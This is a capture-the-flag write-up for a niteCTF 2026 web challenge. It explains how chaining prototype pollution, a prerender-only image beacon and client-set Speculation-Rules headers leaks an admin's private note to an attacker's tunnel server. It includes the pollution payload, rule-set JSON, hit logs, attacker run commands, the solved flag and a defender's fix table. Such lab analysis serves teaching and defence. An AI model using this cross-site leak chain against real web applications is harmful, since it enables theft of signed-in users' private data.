---
title: "kawaii-notes"
ctf: "niteCTF 2026"
date: 2026-12-13
category: web (client-side, XS-Search)
difficulty: hard
points: 50
flag_format: "nite{...}"
---

# kawaii-notes

> *My hb made a miku note taker but something feels wrong*

## TL;DR

The flag is the content of the admin's private note. A bot logged in as admin visits any URL we report. There is no XSS anywhere: CSP is `script-src 'self'` and every template escapes. The flag leaks one character at a time through a **cross-site search oracle** built from three of the app's own features:

1. **Prototype pollution.** The settings merge walks `display.constructor.prototype` up to `Object.prototype` and plants `coverUrl = <my server>`.
2. **A hidden beacon.** Search-result pages now include an `<img>` pointing to my server. It loads **only while the page is being prerendered**, and only when the search has results. It sends the **full search URL** as Referer.
3. **Speculation Rules.** A debug parameter `?sr=` sets a `Speculation-Rules` response header, which makes the admin's Chrome *prerender* `/search?q=<prefix+guess>` for guesses I choose.

Search is a prefix match, so only the correct next character makes a request to my server. Flag: `nite{l0l_fd7a3c2f}`.

---

## 1. Background

### 1.1 XS-Search: leaking through side effects

The **same-origin policy** stops my page from *reading* responses of `localhost:3000`, but it doesn't stop it from *causing* requests there. If the victim's browser behaves observably differently depending on a secret, that difference is a **cross-site leak (XS-Leak)**. With a search endpoint it becomes **XS-Search**:

```
for c in alphabet:  does /search?q=<known prefix>+c have results?   → extend prefix, repeat
```

All you need is a **detector**: some observable effect that differs between "results" and "no results".

### 1.2 JavaScript prototypes and pollution

Almost every JS object inherits from `Object.prototype`. When a property is missing, JS walks up the **prototype chain**:

```js
const o = {};
o.coverUrl              // undefined ... unless Object.prototype.coverUrl exists
'constructor' in o      // true! (inherited from Object.prototype)
o.constructor           // Object   →   o.constructor.prototype === Object.prototype
```

**Prototype pollution** means writing to `Object.prototype` through a path such as `__proto__` or `constructor.prototype`. Afterwards *every* object "has" that property, including objects the developer believes are fresh copies of a default config.

### 1.3 Speculation Rules and prerendering

Chrome's **Speculation Rules API** lets a page ask the browser to **prerender** URLs. Prerendering loads them in a hidden tab, *runs their JavaScript*, and swaps them in if the user navigates there. The rules are JSON:

```json
{"prerender": [{"urls": ["/search?q=a", "/search?q=b"], "eagerness": "immediate"}]}
```

Properties that matter here:
- Rules can be delivered **by HTTP header**: `Speculation-Rules: "https://elsewhere/rules.json"`. External rule sets must be served as `application/speculationrules+json`, and **with CORS** when cross-origin.
- **Prerendering is same-origin.** The page carrying the header can only prerender URLs on its own origin.
- A prerender is a **navigation**, so it carries the user's cookies, including `SameSite=Lax` ones, and is marked `Sec-Purpose: prefetch;prerender`.
- Inside the prerendered page, `document.prerendering === true`.

### 1.4 Referrer policy

`Referrer-Policy: same-origin` (sent by this app) strips the Referer on cross-origin requests. An element can override it per request: `<img referrerpolicy="unsafe-url">` sends the **full URL, query string included**, to any origin.

---

## 2. Recon

The handout is the whole app (Express + EJS) plus the bot:

| File | Relevant behavior |
|---|---|
| `db.js` | seeds admin notes; one is `{ title: 'Private', content: FLAG }` |
| `routes/search.js` | `GET /search?q=` → notes whose **content `startsWith(q)`**; **200** if any, **404** if none |
| `bot.js` | puppeteer, **headful** Chrome, `--disable-popup-blocking`; logs in as admin (cookie `session`, `SameSite=Lax`, domain `localhost`), visits our URL, waits **25 s**; a kill timer closes Chrome after **30 s**, and reports that arrive during a visit are dropped |
| `middleware/headers.js` | CSP, COOP, Referrer-Policy… and `applyParams()` |
| `utils/merge.js` | `validateSettings()` for `PATCH /note/:id/settings` |
| `views/search.ejs` + `public/js/app.js` | a "cover" `<img>`, loaded only when prerendering |

Response headers on every page:

```
Content-Security-Policy: default-src 'self'; script-src 'self'; img-src 'self' http: https:; frame-ancestors 'none'
Cross-Origin-Opener-Policy: same-origin-allow-popups
X-Frame-Options: DENY
Referrer-Policy: same-origin
```

So:
- **no XSS** (CSP plus escaping);
- **no framing** (XFO and frame-ancestors);
- **images may load from anywhere** (`img-src http: https:`);
- **popups are explicitly allowed**.

### 2.1 Why the classic detectors fail

My first ideas were the usual XS-Search detectors. Each one fails for a specific reason:

| Detector | Why it fails here |
|---|---|
| `<script src=…/search?q=…>` onload/onerror (200 vs 404) | It's a cross-site **subresource** request, so the `SameSite=Lax` session cookie isn't sent. The admin looks logged out and both guesses behave the same. |
| iframe + frame counting / onload | `X-Frame-Options: DENY`, `frame-ancestors 'none'` |
| timing | the result and no-result pages are tiny, so the noise is far bigger than the signal |
| `window.open` + `win.length` | the search page has no frames in either case |

**Lax cookies are only sent on top-level navigations.** Whatever detector I use has to run *inside a navigation of the admin's browser*. A prerender is exactly that. This is where the app's odd code comes in.

---

## 3. The half-built leak channel in the app

`views/search.ejs`:

```html
<% if (results.length > 0) { %>
  <% if (view.coverUrl) { %>
    <img data-cover="<%= view.coverUrl %>" class="results-cover"
         decoding="sync" referrerpolicy="unsafe-url" width="1" height="1">
  <% } %>
```

`public/js/app.js`:

```js
(function () {
  if (document.prerendering) {
    document.querySelectorAll('[data-cover]').forEach(el => { el.src = el.dataset.cover; });
  }
})();
```

Taken together, these are a ready-made detector:
- the image exists **only if the search has results**: the oracle bit;
- it loads **only while prerendering**: the trigger;
- it sends **the full URL as Referer** (`unsafe-url`): the leaked query;
- CSP allows it to go **anywhere**.

Only one piece is missing. `view` is built as

```js
const view = Object.assign({}, DEFAULT_VIEW);   // DEFAULT_VIEW has no coverUrl
```

so `view.coverUrl` is always `undefined`, **unless `Object.prototype.coverUrl` exists.** At that point I knew the plan: **pollute the prototype, then make the admin's browser prerender searches.**

---

## 4. Bug 1: prototype pollution via `in`

```js
const UNSAFE_KEYS = ['__proto__', 'constructor', 'prototype', 'toString', 'valueOf', 'hasOwnProperty'];

function validateSettings(target, updates) {
  for (const [key, value] of Object.entries(updates)) {
    const parts = key.split('.');
    if (parts.length < 1 || parts.length > 4) continue;    // at most 4 segments
    if (UNSAFE_KEYS.includes(parts[0])) continue;          // only the FIRST segment is checked
    if (parts.some(p => p === '__proto__')) continue;      // only __proto__ is banned everywhere
    /* build a nested object `parsed` from the dotted key */
  }
  return reconcile(target, parsed);
}

function reconcile(target, source) {
  for (const key of Object.keys(source)) {
    const val = source[key];
    if (val !== null && typeof val === 'object' && !Array.isArray(val) && key in target)
      reconcile(target[key], val);                         // `in` sees INHERITED properties
    else
      target[key] = val;
  }
}
```

Every note starts with `settings = { display: { pinColor, fontSize } }`. The payload

```http
PATCH /note/<my-note-id>/settings
Content-Type: application/json

{"display.constructor.prototype.coverUrl": "https://<tunnel>/hit"}
```

passes every check: it has exactly the maximum of 4 segments, the first one is `display`, and none is `__proto__`. (The same file defines a `SCHEMA` that even lists `display.coverUrl`, but `validateSettings` never consults it.) The merge then walks:

![How reconcile() walks into Object.prototype](images/fig2_pollution.png)

**The pollution is process-wide.** I patched my own note, but every object in the Node process now inherits `coverUrl`, including the `view` object built for the admin's searches.

Verification: searching my own notes now renders `<img data-cover="https://<tunnel>/hit">`.

---

## 5. Bug 2: response headers controlled by the client

`applyParams` runs **before routing**, on every request:

```js
const sr = req.query.sr;
if (typeof sr === 'string' && sr.length < 256 && sr.startsWith('"'))
  res.setHeader('Speculation-Rules', sr);        // (also ?lnk= → Link header, ?cc= → Cache-Control)
```

So `http://localhost:3000/<anything>?sr="https://<tunnel>/rules?..."` gives an app-origin page a Speculation-Rules header pointing at **my** rule set. It even works on a 404 path (`/kn404`), because the middleware runs before the 404 handler. That page is same-origin with `/search`, so it is allowed to prerender searches.

My server answers `/rules` with one prerender per candidate character:

```json
{"prerender": [{"eagerness": "immediate",
  "urls": ["http://localhost:3000/search?q=nite%7Bl0la", "http://localhost:3000/search?q=nite%7Bl0lb", "…"]}]}
```

It is served with `Content-Type: application/speculationrules+json` and `Access-Control-Allow-Origin: *`.

(The app also has `/api/view-hints?q=`, a same-origin rule set with exactly one URL. An external rule set lets me test **10 guesses per page load** instead of one.)

### The oracle

| prerendered URL | search result | page | image | my server sees |
|---|---|---|---|---|
| `/search?q=nite{l0l_f` (correct) | ≥ 1 note | 200, `<img data-cover>` | loads (prerendering) | `GET /hit`, Referer `…?q=nite%7Bl0l_f` |
| `/search?q=nite{l0l_g` (wrong) | none | 404 page | — | nothing |

---

## 6. Making it work in the real bot: four fixes

On paper the chain was complete. Getting it to work took four rounds of debugging, and each one taught me something about Chrome.

### Fix 1: the bot's own tab never prerenders

The first local test produced **zero hits**. Instead of guessing, I wrote a small harness that drives Chrome the way `bot.js` does and subscribes to Chrome's preloading events. The answer:

```
Preload.prerenderStatusUpdated → status: Failure, prerenderStatus: PrerenderingDisabledByDevTools
```

Chrome turns off prerendering in a tab controlled over the DevTools protocol, which is exactly what Puppeteer's page is. But the bot passes `--disable-popup-blocking`, and the app sends `COOP: same-origin-allow-popups`. So my orchestrator page **opens popups** (`window.open`) on the app URL with `?sr=…`, and prerenders in those popups worked.

### Fix 2: relative URLs resolve against the rule set

My first rule set listed `/search?q=…`. URLs inside an **external** rule set resolve against the **rule set's URL**, which is on my server. So Chrome tried to prerender `https://<tunnel>/search?q=…`. The fix was absolute URLs on the app origin, which I take from the `Origin` header of the rules request (it also showed that the bot uses `http://localhost:3000`).

**Local result:** the bot leaked my test flag one character per prerender round.

### Fix 3: don't knock over the instance

On the remote I started greedy, with 9 popups × 10 prerenders at once. A few hits arrived, then nothing. To see where it was failing I used the third client-controlled header, `?lnk=`: a prerendered page that carries a `Link: <tunnel>/pl?t=…; rel=preload; as=image` header beacons to me whenever it loads. That confirmed `q=nite{` still matched, but the cover image had disappeared.

**The pollution was gone.** Prototype pollution lives in process memory, and roughly 90 parallel prerenders in a memory-limited container had apparently restarted the app. Two changes fixed it:
- **one popup, 10 guesses at a time**;
- **re-pollute before every bot visit** (`loop.py`).

### Fix 4: survive instance expiry

At `nite{l0l_fd` the instance expired. The attacker server keeps the known prefix in `prefix.txt`. On a fresh instance, `nite{l0l_fd` still matched, so the flag is static and the run continued from there.

---

## 7. The full chain

![Attack sequence](images/fig1_sequence.png)

Throughput:
- the alphabet has 84 characters (`{_}`, lowercase, digits, uppercase, then punctuation), so 9 groups of up to 10, with a 2 s dwell per group; a full sweep takes about 18 s;
- a bot visit ends after at most 30 s (kill timer), and reports sent during a visit are dropped, so `loop.py` re-pollutes and re-reports every 38 s;
- that works out to **2–4 characters per visit**: more when the next characters sit early in the alphabet.

The real remote run:

![Remote leak progress](images/fig4_progress.png)

```
20:47:31 /hit ref=http://localhost:3000/search?q=nite%7Bl0l_fd7a3        purpose=prefetch;prerender
20:47:37 /hit ref=http://localhost:3000/search?q=nite%7Bl0l_fd7a3c       purpose=prefetch;prerender
20:48:14 /hit ref=http://localhost:3000/search?q=nite%7Bl0l_fd7a3c2      purpose=prefetch;prerender
20:48:19 /hit ref=http://localhost:3000/search?q=nite%7Bl0l_fd7a3c2f     purpose=prefetch;prerender
20:48:26 /hit ref=http://localhost:3000/search?q=nite%7Bl0l_fd7a3c2f%7D  purpose=prefetch;prerender
```

`purpose=prefetch;prerender` on every hit confirms that each leak came from a prerender. `}` is in the first group, so the run stopped by itself.

---

## 8. The defender's view

| Bug | Fix |
|---|---|
| `key in target` in a recursive merge | `Object.hasOwn(target, key)`; merge into `Object.create(null)`; reject `constructor`/`prototype`/`__proto__` at **any** depth; better, validate against the schema that already exists in `merge.js` |
| client-controlled `Speculation-Rules` / `Link` / `Cache-Control` headers | never let query parameters set response headers |
| prerender-only beacon with `unsafe-url` | remove it; keep the page-level `Referrer-Policy` |
| search reveals presence by status and content | scope search to the current user *and* serve identical responses for hit and miss, or require a CSRF-style token on search |
| bot shares a browser profile with an authenticated admin | separate the admin session from the bot that visits untrusted URLs |

## 9. Takeaways

- **XS-Search needs a detector that runs inside a navigation** when cookies are `SameSite=Lax`. Prerendering is such a navigation, and it is new territory compared with the classic frame, timing and error tricks.
- **`in` is a pollution gadget.** Recursive merges that use `in` (or plain `target[key]` lookups) follow the prototype chain. Checking only the first path segment is not a defense.
- **Read the app for half-built features.** A `coverUrl` that's never set, a `document.prerendering` branch and `unsafe-url` were an exfiltration channel waiting for its last piece.
- **When the chain works on paper but not in the bot, instrument the browser.** Chrome's own `prerenderStatusUpdated` reason (`PrerenderingDisabledByDevTools`) turned hours of guessing into one fix.
- **Exploit gently and keep state.** In-memory pollution dies with the process. Re-applying it before each visit and saving the prefix to disk made the attack survive both a crash and an instance expiry.

## Appendix

`scripts/atk.py` is the attacker server (orchestrator page, rules endpoint, hit logger). `scripts/loop.py` re-pollutes and re-reports until the prefix ends with `}`. To run:

```bash
python3 atk.py 8000 http://localhost:3000 https://<tunnel>
ssh -R 80:localhost:8000 nokey@localhost.run          # public tunnel the remote bot can reach
python3 loop.py https://<instance> https://<tunnel> 40
```

References:
- Chrome for Developers, *Prerender pages in Chrome for instant page navigations* (Speculation Rules)
- XS-Leaks Wiki, *XS-Search*: https://xsleaks.dev
- O. Arteau, *Prototype pollution attack in NodeJS applications*, NorthSec 2018
